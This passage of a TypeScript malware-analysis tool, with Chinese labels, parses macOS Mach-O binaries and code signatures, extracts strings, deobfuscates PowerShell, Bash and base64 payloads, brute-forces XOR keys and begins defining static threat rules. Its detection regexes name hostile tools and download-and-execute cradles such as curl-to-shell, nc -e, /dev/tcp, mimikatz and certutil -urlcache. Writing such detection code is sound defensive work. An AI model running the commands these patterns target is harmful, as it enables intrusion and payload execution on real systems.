      if (flags & 0x0100) fl.push('Force Hard');
      if (flags & 0x0200) fl.push('Kill on Invalid');
      sig.flags = fl;

      if (flags & 0x0002) {
        sig.statusLabel = `Ad-Hoc 本地自签名 (${sig.identifier || '无 Ident'}) — 非 Apple Developer 正式签名`;
        findings.push({
          id: 'macho_adhoc',
          severity: 'high',
          category: 'macOS 代码签名',
          mitre: 'T1553.002',
          title: 'macOS Mach-O 仅使用 Ad-Hoc 临时自签名（非正规开发者证书）',
          detail: `Identifier=${sig.identifier || '未知'}，缺少有效 Apple TeamID 与开发者证书链，常见于未公证工具或 macOS 恶意载荷。`,
        });
      } else {
        sig.statusLabel = `已签名 · Identifier: ${sig.identifier || '未知'}${sig.teamId ? ` · TeamID: ${sig.teamId}` : ''}`;
      }
    } else if (subMagic === 0xfade7171 && subLen > 8) {
      // Embedded Entitlements XML plist
      try {
        const xml = new TextDecoder('utf-8', { fatal: false }).decode(
          blob.subarray(slotOffset + 8, slotOffset + subLen),
        );
        sig.entitlementsXml = xml.trim();
        const risky: string[] = [];
        for (const e of MACHO_RISKY_ENTITLEMENTS) {
          if (xml.includes(e.key)) risky.push(`${e.key} (${e.desc})`);
        }
        sig.riskyEntitlements = risky;
        if (risky.length > 0) {
          findings.push({
            id: 'macho_entitlements',
            severity: 'high',
            category: 'macOS 权限声明',
            mitre: 'T1553',
            title: `Mach-O 包含高敏感 Entitlements 权限 (${risky.length} 项)`,
            detail: risky.join('；'),
          });
        }
      } catch {
        // ignore decode error
      }
    } else if (subMagic === 0xfade0b01 && subLen > 16) {
      // CMS / PKCS#7 certificate blob
      const certInfo = parseDerCertMetadata(blob.subarray(slotOffset + 8, slotOffset + subLen));
      sig.subjects = certInfo.subjects;
      sig.issuers = certInfo.issuers;
      sig.dates = certInfo.dates;
    }
  }
  return sig;
}

function cpuNameMachO(cpuType: number): string {
  switch (cpuType >>> 0) {
    case 0x0100000c:
      return 'ARM64 (Apple Silicon)';
    case 0x01000007:
      return 'x86_64 (Intel)';
    case 0x00000007:
      return 'x86 (32-bit)';
    case 0x0000000c:
      return 'ARM';
    default:
      return `CPU 0x${(cpuType >>> 0).toString(16)}`;
  }
}

function parseMachO(bytes: Uint8Array, findings: ArtifactFinding[], fileName = 'sample.macho'): BinaryInfo | undefined {
  if (bytes.length < 32) return undefined;
  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const magicBE = dv.getUint32(0, false);

  let sliceOffset = 0;
  let sliceSize = bytes.length;
  let fatArchitectures: string[] | undefined;

  // Check Universal Fat Binary (0xCAFEBABE with nfat_arch <= 20, distinguishing from Java class files)
  if (magicBE === 0xcafebabe || magicBE === 0xbebafeca) {
    const fatLe = magicBE === 0xbebafeca;
    const nfat = dv.getUint32(4, fatLe);
    if (nfat >= 1 && nfat <= 20 && 8 + nfat * 20 <= bytes.length) {
      fatArchitectures = [];
      for (let i = 0; i < nfat; i++) {
        const off = 8 + i * 20;
        const cputype = dv.getUint32(off, fatLe);
        const archOff = dv.getUint32(off + 8, fatLe);
        const archSize = dv.getUint32(off + 12, fatLe);
        fatArchitectures.push(cpuNameMachO(cputype));
        if (i === 0 && archOff + 32 <= bytes.length) {
          sliceOffset = archOff;
          sliceSize = Math.min(archSize, bytes.length - archOff);
        }
      }
    } else {
      return undefined; // Likely Java .class file
    }
  }

  const slice = bytes.subarray(sliceOffset, sliceOffset + sliceSize);
  if (slice.length < 32) return undefined;
  const sdv = new DataView(slice.buffer, slice.byteOffset, slice.byteLength);
  const m = sdv.getUint32(0, true);
  let is64 = false;
  let le = true;
  if (m === 0xfeedfacf) {
    is64 = true;
    le = true;
  } else if (m === 0xcffaedfe) {
    is64 = true;
    le = false;
  } else if (m === 0xfeedface) {
    is64 = false;
    le = true;
  } else if (m === 0xcefaedfe) {
    is64 = false;
    le = false;
  } else {
    return undefined;
  }

  const u32 = (o: number) => sdv.getUint32(o, le);
  const u64 = (o: number) => {
    const lo = sdv.getUint32(le ? o : o + 4, le);
    const hi = sdv.getUint32(le ? o + 4 : o, le);
    return hi * 0x100000000 + lo;
  };

  const cpuType = u32(4);
  const fileType = u32(12);
  const ncmds = u32(16);
  const flags = u32(24);
  const hdrSize = is64 ? 32 : 28;

  const ftMap: Record<number, string> = {
    1: 'MH_OBJECT',
    2: '可执行程序 (MH_EXECUTE)',
    6: '动态库 (MH_DYLIB)',
    8: '插件包 (MH_BUNDLE)',
    11: '内核扩展 (MH_KEXT_BUNDLE)',
  };

  const sections: BinarySection[] = [];
  const dylibs: string[] = [];
  const compilerHints = new Set<string>();
  let uuidStr: string | undefined;
  let signature: SignatureInfo = {
    signed: false,
    type: 'Unsigned',
    statusLabel: '未包含 LC_CODE_SIGNATURE 代码签名',
    subjects: [],
    issuers: [],
    dates: [],
  };

  let cmdOff = hdrSize;
  for (let i = 0; i < Math.min(ncmds, 256); i++) {
    if (cmdOff + 8 > slice.length) break;
    const cmd = u32(cmdOff);
    const cmdSize = u32(cmdOff + 4);
    if (cmdSize < 8 || cmdOff + cmdSize > slice.length) break;

    if (cmd === 0x19 && cmdSize >= 72) {
      // LC_SEGMENT_64
      const segName = readAscii(slice, cmdOff + 8, 16);
      const vmaddr = u64(cmdOff + 24);
      const vmsize = u64(cmdOff + 32);
      const fileoff = u64(cmdOff + 40);
      const filesize = u64(cmdOff + 48);
      const initprot = u32(cmdOff + 60);
      const nsects = u32(cmdOff + 64);

      const r = Boolean(initprot & 1);
      const w = Boolean(initprot & 2);
      const x = Boolean(initprot & 4);
      const perms = `${r ? 'R' : '-'}${w ? 'W' : '-'}${x ? 'X' : '-'}`;
      const ent = filesize > 0 && fileoff < slice.length ? calcEntropy(slice, fileoff, filesize) : 0;
      const sFlags: string[] = [];
      if (w && x) sFlags.push('RWX 可写可执行');
      if (ent >= 7.2 && filesize >= 512) sFlags.push('高熵(加壳/加密)');

      sections.push({
        name: segName || `SEG_${i}`,
        virtualAddr: `0x${vmaddr.toString(16).padStart(8, '0')}`,
        virtualSize: vmsize,
        rawOffset: fileoff,
        rawSize: filesize,
        permissions: perms,
        entropy: ent,
        flags: sFlags,
      });

      // Check nested sections for Go/Swift hints
      for (let s = 0; s < Math.min(nsects, 64); s++) {
        const sOff = cmdOff + 72 + s * 80;
        if (sOff + 32 > cmdOff + cmdSize) break;
        const sectName = readAscii(slice, sOff, 16);
        if (sectName.includes('gopclntab')) compilerHints.add('Go (Golang)');
        if (sectName.includes('swift')) compilerHints.add('Swift');
      }
    } else if (cmd === 0x01 && cmdSize >= 56) {
      // LC_SEGMENT (32-bit)
      const segName = readAscii(slice, cmdOff + 8, 16);
      const vmaddr = u32(cmdOff + 24);
      const vmsize = u32(cmdOff + 28);
      const fileoff = u32(cmdOff + 32);
      const filesize = u32(cmdOff + 36);
      const initprot = u32(cmdOff + 44);
      const perms = `${initprot & 1 ? 'R' : '-'}${initprot & 2 ? 'W' : '-'}${initprot & 4 ? 'X' : '-'}`;
      sections.push({
        name: segName || `SEG_${i}`,
        virtualAddr: `0x${vmaddr.toString(16).padStart(8, '0')}`,
        virtualSize: vmsize,
        rawOffset: fileoff,
        rawSize: filesize,
        permissions: perms,
        entropy: filesize > 0 && fileoff < slice.length ? calcEntropy(slice, fileoff, filesize) : 0,
        flags: [],
      });
    } else if ([0x0c, 0x80000018, 0x8000001f, 0x20].includes(cmd) && cmdSize >= 24) {
      // LC_LOAD_DYLIB / WEAK / REEXPORT / LAZY
      const strOff = u32(cmdOff + 8);
      if (strOff < cmdSize) {
        const path = readAscii(slice, cmdOff + strOff, cmdSize - strOff);
        if (path) dylibs.push(path);
      }
    } else if (cmd === 0x1b && cmdSize >= 24) {
      // LC_UUID
      const h = toHexBytes(slice.subarray(cmdOff + 8, cmdOff + 24)).toUpperCase();
      uuidStr = `${h.slice(0, 8)}-${h.slice(8, 12)}-${h.slice(12, 16)}-${h.slice(16, 20)}-${h.slice(20)}`;
    } else if (cmd === 0x1d && cmdSize >= 16) {
      // LC_CODE_SIGNATURE
      const dataOff = u32(cmdOff + 8);
      const dataSize = u32(cmdOff + 12);
      if (dataOff > 0 && dataOff + dataSize <= slice.length) {
        signature = parseMachOCodeSignature(slice.subarray(dataOff, dataOff + dataSize), findings);
        const verification = verifyMachOCodeSignature(
          slice,
          dataOff,
          dataSize,
          { md5: computeMD5, sha1: computeSHA1, sha256: computeSHA256 },
          fileName,
        );
        signature.verification = verification;
        if (verification.integrityStatus === 'tampered') {
          signature.statusLabel = `macOS CodeSignature 完整性校验失败（签名后已被篡改！）`;
          findings.push({
            id: 'macho_sig_tampered',
            severity: 'critical',
            category: 'macOS 代码签名防篡改',
            mitre: 'T1553.002',
            title: `macOS Mach-O CodeDirectory (${verification.algorithm}) 哈希校验失败！`,
            detail: verification.summary,
          });
        }
      }
    }

    cmdOff += cmdSize;
  }

  // Flag suspicious dylibs
  const suspDylibs = dylibs.filter((d) => /^(\/tmp\/|\/var\/tmp\/|\/Users\/|@rpath)/i.test(d));
  if (suspDylibs.length > 0) {
    findings.push({
      id: 'macho_dylib',
      severity: 'high',
      category: '动态库依赖',
      mitre: 'T1574.006',
      title: `Mach-O 引用非常规路径动态库 (${suspDylibs.length} 项)`,
      detail: suspDylibs.join(', '),
    });
  }
  if (!signature.signed) {
    signature.verification = verifyMachOCodeSignature(
      slice,
      0,
      0,
      { md5: computeMD5, sha1: computeSHA1, sha256: computeSHA256 },
      fileName,
    );
    findings.push({
      id: 'macho_unsigned',
      severity: 'high',
      category: 'macOS 代码签名',
      title: 'Mach-O 程序完全未签名',
      detail: '现代 macOS (特别是 Apple Silicon) 要求所有合法程序至少包含签名，完全未签名的二进制文件极度可疑。',
    });
  }

  const machOExt = parseMachOExtendedMetadata(slice, is64, le, ncmds, readAscii, computeSHA256);
  if (machOExt.rpaths?.some((p) => /^(\/tmp|\/var\/tmp|\/Users\/)/i.test(p))) {
    findings.push({
      id: 'macho_risky_rpath',
      severity: 'high',
      category: '动态库劫持风险',
      mitre: 'T1574.006',
      title: 'Mach-O 配置了可写目录 LC_RPATH 搜索路径',
      detail: `RPATH=${machOExt.rpaths.join(', ')}`,
    });
  }

  return {
    platform: 'macOS',
    formatLabel: fatArchitectures
      ? `Mach-O Universal Fat (${fatArchitectures.length} 架构)`
      : is64
        ? 'Mach-O 64-bit'
        : 'Mach-O 32-bit',
    architecture: fatArchitectures ? fatArchitectures.join(' + ') : cpuNameMachO(cpuType),
    subType: ftMap[fileType] || `FileType #${fileType}`,
    mitigations: [
      { name: 'PIE', enabled: Boolean(flags & 0x200000) },
      { name: 'No Stack Exec', enabled: !Boolean(flags & 0x20000), riskNote: '允许栈执行' },
      { name: 'No Heap Exec', enabled: Boolean(flags & 0x1000000) },
      { name: 'Signed', enabled: signature.signed },
      {
        name: 'Hardened Runtime',
        enabled: Boolean(signature.flags?.includes('Hardened Runtime')),
      },
    ],
    sections,
    libraries: dylibs.map((d) => ({ name: d, functions: [] })),
    suspiciousApis: [],
    exports: [],
    buildId: uuidStr,
    compilerHints: Array.from(compilerHints),
    fatArchitectures,
    signature,
    extended: machOExt,
  };
}

/* ============================================================================
   7. Strings Extraction (ASCII + UTF-16LE)
   ============================================================================ */

function extractAllStrings(bytes: Uint8Array): ExtractedStringsBucket {
  const interesting: Array<{ offset: string; encoding: 'ASCII' | 'UTF-16LE'; value: string }> = [];
  const urls = new Set<string>();
  const ips = new Set<string>();
  const paths = new Set<string>();
  const registry = new Set<string>();
  const commands = new Set<string>();

  const maxScan = Math.min(bytes.length, 2 * 1024 * 1024); // Cap head scan at 2MB for smooth browser responsiveness
  let totalExtracted = 0;

  const classify = (s: string, offset: number, encoding: 'ASCII' | 'UTF-16LE') => {
    totalExtracted++;
    if (interesting.length < 400) {
      interesting.push({
        offset: `0x${offset.toString(16).padStart(6, '0')}`,
        encoding,
        value: s.slice(0, 260),
      });
    }
    if (/https?:\/\/[^\s"'<>]+/i.test(s)) {
      const m = s.match(/https?:\/\/[^\s"'<>]+/gi);
      m?.forEach((u) => urls.add(u));
    }
    if (/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/.test(s)) {
      const m = s.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g);
      m?.forEach((ip) => {
        if (!ip.startsWith('0.') && ip !== '127.0.0.1') ips.add(ip);
      });
    }
    if (/(?:[A-Za-z]:\\[\w\s.\\-]{3,}|\\\\[A-Za-z0-9._-]+\\[\w$.-]+|\/(?:etc|tmp|var|dev\/shm|usr\/local|Library\/Launch)\/[^\s"'<>]{2,})/.test(s)) {
      if (paths.size < 80) paths.add(s.slice(0, 180));
    }
    if (/(?:HKEY_|HKLM\\|HKCU\\|CurrentVersion\\Run|Policies\\System|ControlSet001)/i.test(s)) {
      if (registry.size < 60) registry.add(s.slice(0, 180));
    }
    if (
      /(powershell|cmd\.exe|wscript|cscript|mshta|certutil|bitsadmin|vssadmin|mimikatz|lsass|cobalt|beacon|meterpreter|xmrig|stratum\+tcp|\/dev\/tcp|chmod\s+\+x|curl\s+|wget\s+|osascript|security\s+find-|launchctl|nc\s+-e|base64\s+-d|amsi|etw)/i.test(
        s,
      )
    ) {
      if (commands.size < 80) commands.add(s.slice(0, 220));
    }
  };

  // Pass 1: ASCII strings (length >= 5)
  let runStart = -1;
  let runBuf = '';
  for (let i = 0; i < maxScan; i++) {
    const b = bytes[i];
    if (b >= 32 && b <= 126) {
      if (runStart < 0) runStart = i;
      if (runBuf.length < 300) runBuf += String.fromCharCode(b);
    } else {
      if (runBuf.length >= 5) classify(runBuf, runStart, 'ASCII');
      runStart = -1;
      runBuf = '';
    }
  }
  if (runBuf.length >= 5) classify(runBuf, runStart, 'ASCII');

  // Pass 2: UTF-16LE strings (length >= 5, common in Windows PE & PowerShell)
  runStart = -1;
  runBuf = '';
  for (let i = 0; i + 1 < maxScan; i += 2) {
    const lo = bytes[i];
    const hi = bytes[i + 1];
    if (hi === 0 && lo >= 32 && lo <= 126) {
      if (runStart < 0) runStart = i;
      if (runBuf.length < 300) runBuf += String.fromCharCode(lo);
    } else {
      if (runBuf.length >= 5) classify(runBuf, runStart, 'UTF-16LE');
      runStart = -1;
      runBuf = '';
    }
  }
  if (runBuf.length >= 5) classify(runBuf, runStart, 'UTF-16LE');

  return {
    urls: Array.from(urls).slice(0, 60),
    ips: Array.from(ips).slice(0, 60),
    paths: Array.from(paths),
    registry: Array.from(registry),
    commands: Array.from(commands),
    interesting,
    totalExtracted,
  };
}

/* ============================================================================
   8. Multi-Layer Script & Command De-obfuscation Pipeline
   ============================================================================ */

function decodeB64Bytes(b64: string): Uint8Array | null {
  try {
    const clean = b64.replace(/\s+/g, '');
    if (clean.length < 8 || !/^[A-Za-z0-9+/=_-]+$/.test(clean)) return null;
    const norm = clean.replace(/-/g, '+').replace(/_/g, '/');
    const padded = norm + '='.repeat((4 - (norm.length % 4)) % 4);
    const bin = atob(padded);
    const out = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
    return out;
  } catch {
    return null;
  }
}

function bytesToReadableText(bytes: Uint8Array): { text: string; isUtf16: boolean } | null {
  if (bytes.length === 0) return null;
  // Check GZIP magic
  if (bytes.length > 4 && bytes[0] === 0x1f && bytes[1] === 0x8b) {
    try {
      const dec = gunzipSync(bytes);
      const t = new TextDecoder('utf-8', { fatal: false }).decode(dec);
      if (t.length > 0) return { text: t, isUtf16: false };
    } catch {
      // fallthrough
    }
  }
  // Check Zlib magic (0x78 0x9c / 0x78 0xda / 0x78 0x01)
  if (bytes.length > 4 && bytes[0] === 0x78 && [0x01, 0x5e, 0x9c, 0xda].includes(bytes[1])) {
    try {
      const dec = unzlibSync(bytes);
      const t = new TextDecoder('utf-8', { fatal: false }).decode(dec);
      if (t.length > 0) return { text: t, isUtf16: false };
    } catch {
      // fallthrough
    }
  }

  // Check UTF-16LE (PowerShell -enc)
  if (bytes.length >= 6 && bytes.length % 2 === 0) {
    let nullHigh = 0;
    for (let i = 1; i < bytes.length; i += 2) if (bytes[i] === 0) nullHigh++;
    if (nullHigh / (bytes.length / 2) >= 0.65) {
      let s = '';
      for (let i = 0; i < bytes.length; i += 2) {
        s += String.fromCharCode(bytes[i] | (bytes[i + 1] << 8));
      }
      return { text: s, isUtf16: true };
    }
  }

  // Plain UTF-8 check
  let printable = 0;
  for (let i = 0; i < bytes.length; i++) {
    const b = bytes[i];
    if ((b >= 32 && b <= 126) || b === 9 || b === 10 || b === 13 || b >= 128) printable++;
  }
  if (printable / bytes.length >= 0.78) {
    return { text: new TextDecoder('utf-8', { fatal: false }).decode(bytes), isUtf16: false };
  }
  return null;
}

export function detectScriptLanguage(text: string, fileName?: string): string {
  const ext = (fileName || '').toLowerCase().split('.').pop() || '';
  if (ext === 'ps1' || ext === 'psm1') return 'PowerShell';
  if (ext === 'sh' || ext === 'bash' || ext === 'zsh') return 'Bash / Shell';
  if (ext === 'bat' || ext === 'cmd') return 'Windows Batch';
  if (ext === 'py') return 'Python';
  if (ext === 'js' || ext === 'jse' || ext === 'mjs') return 'JavaScript / JScript';
  if (ext === 'vbs' || ext === 'vbe' || ext === 'hta') return 'VBScript / HTA';
  if (ext === 'php') return 'PHP';

  if (/\b(powershell|pwsh|Invoke-Expression|New-Object|DownloadString|FromBase64String|-[Ee]nc(?:odedCommand)?)\b/i.test(text)) {
    return 'PowerShell';
  }
  if (
    /^#!\/.*(?:bash|sh|zsh)/m.test(text) ||
    /\$\{IFS\}|\$'\\x|\/dev\/tcp\//.test(text) ||
    /\b(curl\s+.*\|\s*(?:ba)?sh|chmod\s+\+x|base64\s+-d)\b/i.test(text)
  ) {
    return 'Bash / Shell';
  }
  if (/\b(import\s+(?:os|sys|socket|base64|zlib|subprocess)|exec\s*\(|__import__)\b/.test(text)) {
    return 'Python';
  }
  if (/(WScript\.Shell|CreateObject\s*\(|ActiveXObject|eval\s*\(|String\.fromCharCode|atob\s*\()/i.test(text)) {
    return 'JavaScript / VBScript';
  }
  if (/<\?php|\b(gzinflate|base64_decode|shell_exec|passthru)\s*\(/i.test(text)) {
    return 'PHP / Webshell';
  }
  if (/\b(@echo\s+off|cmd\.exe|certutil|bitsadmin|reg\s+add|schtasks|vssadmin)\b/i.test(text)) {
    return 'Windows Batch / CMD';
  }
  return '通用命令 / 文本载荷';
}

export function runDeobfuscationPipeline(rawInput: string): {
  layers: DeobfuscationLayer[];
  finalText: string;
} {
  const layers: DeobfuscationLayer[] = [];
  let current = rawInput.trim();
  if (!current) return { layers, finalText: '' };

  for (let round = 0; round < 10; round++) {
    let changed = false;

    // 0. Static Expression Solver (Env-var indexing, .Replace chains, -split octal/hex/dec, arithmetic [char], XOR loops)
    const solved = runStaticSolverStep(current);
    if (solved && solved.output !== current) {
      current = solved.output;
      layers.push({
        step: layers.length + 1,
        technique: solved.technique,
        description: solved.description,
        output: current,
      });
      changed = true;
      continue;
    }

    // 1. PowerShell backtick removal (e.g. I`E`X -> IEX, N`ew-O`bject -> New-Object)
    if (/`[A-Za-z0-9_.-]/.test(current) && !current.includes('```')) {
      const cleaned = current.replace(/`([A-Za-z0-9_.:/-])/g, '$1');
      if (cleaned !== current && (current.match(/`/g)?.length || 0) >= 2) {
        current = cleaned;
        layers.push({
          step: layers.length + 1,
          technique: 'PowerShell 反引号去混淆',
          description: '移除插入在关键字内部的反引号转义字符 (`)',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 2. Bash ${IFS} normalization & $'\x..' ANSI-C hex escape decoding
    if (/\$\{IFS\}|\$'(\\x[0-9a-fA-F]{2}|\\[0-7]{3})+'/.test(current)) {
      let next = current.replace(/\$\{IFS\}/g, ' ');
      next = next.replace(/\$'((?:\\x[0-9a-fA-F]{2}|\\[0-7]{3}|[^'])+)'/g, (_m, inner) => {
        return inner
          .replace(/\\x([0-9a-fA-F]{2})/g, (_: string, h: string) =>
            String.fromCharCode(parseInt(h, 16)),
          )
          .replace(/\\([0-7]{3})/g, (_: string, o: string) =>
            String.fromCharCode(parseInt(o, 8)),
          );
      });
      if (next !== current) {
        current = next;
        layers.push({
          step: layers.length + 1,
          technique: 'Shell ANSI-C / ${IFS} 还原',
          description: "还原 Bash $'\\x..' 十六进制转义与 ${IFS} 空格替换",
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 3. PowerShell -f Format Operator unfolding: ("{1}{0}" -f "EX","I") -> "IEX"
    const fmtRegex = /\(\s*['"]([^'"]*\{\d+\}[^'"]*)['"]\s*-f\s*([^)]+)\)/gi;
    if (fmtRegex.test(current)) {
      const next = current.replace(fmtRegex, (full, template: string, argsRaw: string) => {
        const args = Array.from(argsRaw.matchAll(/['"]([^'"]*)['"]/g)).map((m) => m[1]);
        if (args.length === 0) return full;
        const resolved = template.replace(/\{(\d+)\}/g, (_, idx) => args[Number(idx)] ?? '');
        return `'${resolved}'`;
      });
      if (next !== current) {
        current = next;
        layers.push({
          step: layers.length + 1,
          technique: 'PowerShell -f 格式化重组',
          description: '展开字符串格式化占位符 ("{1}{0}" -f ...)',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 4. String concatenation folding ('ht'+'tp://' + '1.2.3.4')
    if (/['"][^'"]{1,80}['"]\s*\+\s*['"][^'"]{1,80}['"]/.test(current)) {
      let next = current;
      for (let k = 0; k < 10; k++) {
        const folded = next
          .replace(/'([^']*)'\s*\+\s*'([^']*)'/g, "'$1$2'")
          .replace(/"([^"]*)"\s*\+\s*"([^"]*)"/g, '"$1$2"');
        if (folded === next) break;
        next = folded;
      }
      if (next !== current) {
        current = next;
        layers.push({
          step: layers.length + 1,
          technique: '字符串拼接折叠',
          description: '合并被拆分拼接的字符串常量片段',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 5. Char-code arrays: String.fromCharCode(...), [char[]](...), chr(...)
    const charArrMatch = current.match(
      /(?:String\.fromCharCode|\[char\[\]\]|chr)\s*\(\s*([\d,\s+xXa-fA-F]{10,})\s*\)/i,
    );
    if (charArrMatch) {
      const nums = charArrMatch[1]
        .split(/[,\s+]+/)
        .map((n) => Number(n.trim()))
        .filter((n) => Number.isFinite(n) && n >= 9 && n <= 126);
      if (nums.length >= 6) {
        const decoded = String.fromCharCode(...nums);
        current = decoded;
        layers.push({
          step: layers.length + 1,
          technique: '字符编码数组还原 (fromCharCode / [char])',
          description: `将 ${nums.length} 个 ASCII 数值还原为明文脚本`,
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 6. PowerShell -enc / -EncodedCommand
    const psEnc = current.match(/-(?:e|ec|enc|encodedcommand)\s+['"]?([A-Za-z0-9+/=]{16,})['"]?/i);
    if (psEnc) {
      const bytes = decodeB64Bytes(psEnc[1]);
      const parsed = bytes ? bytesToReadableText(bytes) : null;
      if (parsed && parsed.text.trim() && parsed.text.trim() !== current) {
        current = parsed.text.trim();
        layers.push({
          step: layers.length + 1,
          technique: parsed.isUtf16
            ? 'PowerShell -EncodedCommand (UTF-16LE Base64)'
            : 'PowerShell -EncodedCommand Base64',
          description: '自动提取并解码 -enc 参数携带的加密命令载荷',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 7. Embedded Base64 + Gzip / Deflate / Zlib (PowerShell FromBase64String / Python b64decode / JS atob / Bash base64 -d)
    const b64FuncMatch =
      current.match(
        /(?:FromBase64String|b64decode|base64_decode|atob)\s*\(\s*['"]([A-Za-z0-9+/=\s_-]{20,})['"]\s*\)/i,
      ) ||
      current.match(/echo\s+['"]?([A-Za-z0-9+/=]{20,})['"]?\s*\|\s*base64\s+-d/i);

    if (b64FuncMatch) {
      const bytes = decodeB64Bytes(b64FuncMatch[1]);
      if (bytes) {
        let decodedText: string | null = null;
        let techName = 'Base64 内嵌载荷解码';
        // Try Gzip / Zlib / Raw Deflate (PowerShell IO.Compression.DeflateStream / PHP gzinflate)
        if (/DeflateStream|gzinflate/i.test(current)) {
          try {
            const rawInf = inflateSync(bytes);
            decodedText = new TextDecoder('utf-8', { fatal: false }).decode(rawInf);
            techName = 'Base64 + Raw Deflate 解压还原';
          } catch {
            // fallback
          }
        }
        if (!decodedText) {
          const parsed = bytesToReadableText(bytes);
          if (parsed) {
            decodedText = parsed.text;
            if (bytes[0] === 0x1f && bytes[1] === 0x8b) techName = 'Base64 + Gzip 自动解压还原';
            else if (bytes[0] === 0x78) techName = 'Base64 + Zlib 自动解压还原';
            else if (parsed.isUtf16) techName = 'Base64 (UTF-16LE) 解码';
          }
        }
        if (decodedText && decodedText.trim() && decodedText.trim() !== current) {
          current = decodedText.trim();
          layers.push({
            step: layers.length + 1,
            technique: techName,
            description: '提取函数调用中的 Base64 字符串并完成解码/解压',
            output: current,
          });
          changed = true;
          continue;
        }
      }
    }

    // 8. Standalone raw Base64 blob
    const compact = current.replace(/\s+/g, '');
    if (compact.length >= 24 && compact.length % 4 === 0 && /^[A-Za-z0-9+/]+=*$/.test(compact)) {
      const bytes = decodeB64Bytes(compact);
      const parsed = bytes ? bytesToReadableText(bytes) : null;
      if (parsed && parsed.text.trim() && parsed.text.trim() !== current) {
        current = parsed.text.trim();
        layers.push({
          step: layers.length + 1,
          technique:
            bytes && bytes[0] === 0x1f && bytes[1] === 0x8b
              ? '纯 Base64 + Gzip 解压'
              : parsed.isUtf16
                ? '纯 Base64 (UTF-16LE) 解码'
                : '纯 Base64 解码',
          description: '整段文本为 Base64 编码载荷，已自动还原',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 9. URL Encoding (%XX)
    if (/(%[0-9a-fA-F]{2}){4,}/.test(current)) {
      try {
        const dec = decodeURIComponent(current);
        if (dec !== current) {
          current = dec;
          layers.push({
            step: layers.length + 1,
            technique: 'URL 百分号编码还原',
            description: '解码 %XX URL 编码载荷',
            output: current,
          });
          changed = true;
          continue;
        }
      } catch {
        // ignore invalid percent sequences
      }
    }

    // 10. Unicode / Hex escape sequences (\uXXXX or \xXX)
    if (/(\\u[0-9a-fA-F]{4}){3,}|(\\x[0-9a-fA-F]{2}){4,}/.test(current)) {
      const dec = current
        .replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
        .replace(/\\x([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
      if (dec !== current) {
        current = dec;
        layers.push({
          step: layers.length + 1,
          technique: 'Unicode / Hex 转义还原',
          description: '解码 \\uXXXX / \\xXX 字符转义序列',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // 11. Pure Hex stream (xxd / hex shellcode / hex string)
    const hexOnly = current.replace(/(?:0x|\\x|[\s,:;-])+/gi, '');
    if (
      hexOnly.length >= 24 &&
      hexOnly.length % 2 === 0 &&
      /^[0-9a-fA-F]+$/.test(hexOnly) &&
      hexOnly.length >= current.replace(/\s+/g, '').length * 0.7
    ) {
      const bytes = new Uint8Array(hexOnly.length / 2);
      for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(hexOnly.slice(i * 2, i * 2 + 2), 16);
      const parsed = bytesToReadableText(bytes);
      if (parsed && parsed.text.trim()) {
        current = parsed.text.trim();
        layers.push({
          step: layers.length + 1,
          technique: 'Hex 十六进制流还原',
          description: '将连续十六进制编码还原为可读明文',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    if (!changed) break;
  }

  return { layers, finalText: current };
}

/** Interactive Single-Byte XOR Brute-Forcer (0x01..0xFF) */
export function bruteforceSingleByteXor(input: Uint8Array, limit = 8): XorCandidate[] {
  const sample = input.length > 8192 ? input.subarray(0, 8192) : input;
  const keywords = [
    'http://',
    'https://',
    'powershell',
    'cmd.exe',
    '/bin/sh',
    '/bin/bash',
    'This program',
    'kernel32',
    'VirtualAlloc',
    'Invoke-',
    'Mozilla',
    'curl ',
    'wget ',
    'SELECT ',
  ];
  const results: XorCandidate[] = [];

  for (let key = 1; key <= 255; key++) {
    let printable = 0;
    let letters = 0;
    let text = '';
    for (let i = 0; i < sample.length; i++) {
      const b = sample[i] ^ key;
      if ((b >= 32 && b <= 126) || b === 9 || b === 10 || b === 13) {
        printable++;
        if ((b >= 65 && b <= 90) || (b >= 97 && b <= 122)) letters++;
        if (text.length < 320) text += String.fromCharCode(b);
      } else if (text.length < 320) {
        text += '.';
      }
    }
    const printRatio = printable / Math.max(1, sample.length);
    const letterRatio = letters / Math.max(1, sample.length);
    const fullLower =
      printRatio > 0.65
        ? Array.from(sample, (b) => String.fromCharCode(b ^ key))
            .join('')
            .toLowerCase()
        : text.toLowerCase();
    const matched = keywords.filter((kw) => fullLower.includes(kw.toLowerCase()));
    const score = Math.round(printRatio * 60 + letterRatio * 30 + matched.length * 25);
    if (score >= 48 || matched.length > 0) {
      results.push({
        keyHex: `0x${key.toString(16).padStart(2, '0').toUpperCase()}`,
        keyDec: key,
        score,
        preview: text.replace(/[\r\n]+/g, ' ').slice(0, 180),
        matchedKeywords: matched,
      });
    }
  }

  return results.sort((a, b) => b.score - a.score).slice(0, limit);
}

/* ============================================================================
   9. Script & Binary Static Threat Rules
   ============================================================================ */

const TEXT_THREAT_RULES: Array<{
  id: string;
  severity: HostSeverity;
  category: string;
  mitre: string;
  title: string;
  re: RegExp;
}> = [
  {
    id: 'SCR-01',
    severity: 'critical',
    category: '远程下载执行',
    mitre: 'T1105 / T1059',
    title: '检测到无文件远程拉取并直接执行载荷 (Download Cradle)',
    re: /(DownloadString|DownloadData|IEX\s*\(|Invoke-Expression|curl\s+[^|\n]*\|\s*(?:ba)?sh|wget\s+[^|\n]*\|\s*(?:ba)?sh|certutil\s+.*-urlcache|bitsadmin\s+\/transfer|mshta\s+https?:)/i,
  },
  {
    id: 'SCR-02',
